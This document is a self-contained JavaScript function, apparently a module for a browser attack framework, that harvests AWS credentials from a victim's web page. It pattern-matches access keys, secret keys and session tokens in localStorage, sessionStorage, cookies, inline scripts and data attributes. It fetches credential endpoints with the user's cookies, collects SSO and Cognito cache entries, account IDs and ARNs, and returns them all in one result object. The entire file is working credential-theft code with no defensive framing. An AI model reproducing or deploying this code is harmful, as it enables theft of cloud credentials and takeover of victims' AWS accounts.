// Extract AWS credentials from storage, cookies, scripts, and metadata
(async function(args, report) {
  var result = { credentials: [], tokens: [], metadata: {}, url: window.location.href, timestamp: Date.now() };
  var accessKeyPattern = /(?:^|[^A-Z0-9])((?:AKIA|ASIA)[A-Z0-9]{16})(?:[^A-Z0-9]|$)/g;
  var secretKeyPattern = /[A-Za-z0-9\/+=]{40}/;

  function addCred(source, data) {
    data.source = source;
    data.foundAt = Date.now();
    result.credentials.push(data);
  }

  function addToken(source, key, value) {
    result.tokens.push({ source: source, key: key, value: value.substring(0, 2048) });
  }

  function scanText(text, source) {
    if (!text) return;
    var match;
    accessKeyPattern.lastIndex = 0;
    while ((match = accessKeyPattern.exec(text)) !== null) {
      var accessKey = match[1];
      var surrounding = text.substring(Math.max(0, match.index - 200), match.index + 200);
      var secretMatch = surrounding.match(secretKeyPattern);
      addCred(source, {
        accessKeyId: accessKey,
        secretAccessKey: secretMatch ? secretMatch[0] : null,
        type: accessKey.startsWith('ASIA') ? 'temporary' : 'permanent'
      });
    }

    var stsPatterns = [
      /["']?sessionToken["']?\s*[:=]\s*["']([A-Za-z0-9\/+=]+)["']/gi,
      /["']?SecurityToken["']?\s*[:=]\s*["']([A-Za-z0-9\/+=]+)["']/gi
    ];
    for (var i = 0; i < stsPatterns.length; i++) {
      stsPatterns[i].lastIndex = 0;
      while ((match = stsPatterns[i].exec(text)) !== null) {
        if (match[1].length > 50) {
          addToken(source, 'sessionToken', match[1]);
        }
      }
    }
  }

  function scanStorage(storage, storageName) {
    try {
      for (var i = 0; i < storage.length; i++) {
        var key = storage.key(i);
        var value = storage.getItem(key);
        if (!value) continue;

        if (/aws|amazon|cognito|amplify|sso|sts|iam|credential|accessKey|secretKey|sessionToken/i.test(key)) {
          addToken(storageName, key, value);
          try {
            var parsed = JSON.parse(value);
            if (parsed.accessKeyId || parsed.AccessKeyId) {
              addCred(storageName + ':' + key, {
                accessKeyId: parsed.accessKeyId || parsed.AccessKeyId,
                secretAccessKey: parsed.secretAccessKey || parsed.SecretAccessKey || null,
                sessionToken: parsed.sessionToken || parsed.SessionToken || null,
                type: 'parsed'
              });
            }
            if (parsed.Credentials) {
              addCred(storageName + ':' + key, {
                accessKeyId: parsed.Credentials.AccessKeyId,
                secretAccessKey: parsed.Credentials.SecretAccessKey || null,
                sessionToken: parsed.Credentials.SessionToken || null,
                expiration: parsed.Credentials.Expiration || null,
                type: 'sts'
              });
            }
          } catch(e) {}
        }

        scanText(value, storageName + ':' + key);
      }
    } catch(e) {}
  }

  try { scanStorage(localStorage, 'localStorage'); } catch(e) {}
  try { scanStorage(sessionStorage, 'sessionStorage'); } catch(e) {}

  try {
    var raw = document.cookie;
    if (raw) {
      var pairs = raw.split(';');
      for (var i = 0; i < pairs.length; i++) {
        var pair = pairs[i].trim();
        var eqIdx = pair.indexOf('=');
        if (eqIdx < 0) continue;
        var name = pair.substring(0, eqIdx).trim();
        var value = pair.substring(eqIdx + 1).trim();
        if (/aws|amazon|credentials|token|session/i.test(name)) {
          addToken('cookie', name, value);
          try { scanText(decodeURIComponent(value), 'cookie:' + name); } catch(e) {}
        }
      }
    }
  } catch(e) {}

  try {
    var scripts = document.querySelectorAll('script');
    for (var s = 0; s < scripts.length; s++) {
      var content = scripts[s].textContent;
      if (content && content.length < 500000) {
        scanText(content, 'script[' + s + ']');
      }
    }
  } catch(e) {}

  try {
    var els = document.querySelectorAll('[data-credentials], [data-aws], [data-config]');
    for (var d = 0; d < els.length; d++) {
      var attrs = els[d].attributes;
      for (var a = 0; a < attrs.length; a++) {
        if (/^data-/.test(attrs[a].name)) {
          scanText(attrs[a].value, 'data-attr:' + attrs[a].name);
        }
      }
    }
  } catch(e) {}

  var metadataEndpoints = [
    { url: '/meta/iam/security-credentials', name: 'iam-credentials' },
    { url: '/api/account/credentials', name: 'account-credentials' },
    { url: '/federation/credentials', name: 'federation' },
    { url: '/console/home/credentials', name: 'console-credentials' }
  ];

  try {
    var fetches = metadataEndpoints.map(function(ep) {
      return fetch(ep.url, { credentials: 'include' })
        .then(function(r) {
          if (!r.ok) return null;
          return r.text().then(function(text) {
            try {
              var data = JSON.parse(text);
              result.metadata[ep.name] = data;
              if (data.AccessKeyId || data.accessKeyId) {
                addCred('metadata:' + ep.name, {
                  accessKeyId: data.AccessKeyId || data.accessKeyId,
                  secretAccessKey: data.SecretAccessKey || data.secretAccessKey || null,
                  sessionToken: data.SessionToken || data.sessionToken || null,
                  expiration: data.Expiration || data.expiration || null,
                  type: 'metadata'
                });
              }
            } catch(e) {
              scanText(text, 'metadata:' + ep.name);
            }
          });
        })
        .catch(function() { return null; });
    });
    await Promise.all(fetches);
  } catch(e) {}

  try {
    var ssoKeys = [];
    for (var j = 0; j < localStorage.length; j++) {
      var k = localStorage.key(j);
      if (/sso|aws-amplify-cacheitems|CognitoIdentityServiceProvider/i.test(k)) {
        ssoKeys.push({ key: k, value: localStorage.getItem(k) });
      }
    }
    if (ssoKeys.length > 0) {
      result.metadata.sso = ssoKeys;
    }
  } catch(e) {}

  try {
    result.metadata.accountId = null;
    var _pageHtml = (document.body || document.documentElement).innerHTML;
    var accountMatch = _pageHtml.match(/(\d{4}-\d{4}-\d{4})/);
    if (accountMatch) {
      result.metadata.accountId = accountMatch[1].replace(/-/g, '');
    }
    var arnMatch = _pageHtml.match(/arn:aws:[^"'\s<]+/);
    if (arnMatch) {
      result.metadata.arn = arnMatch[0];
    }
  } catch(e) {}

  return result;
})
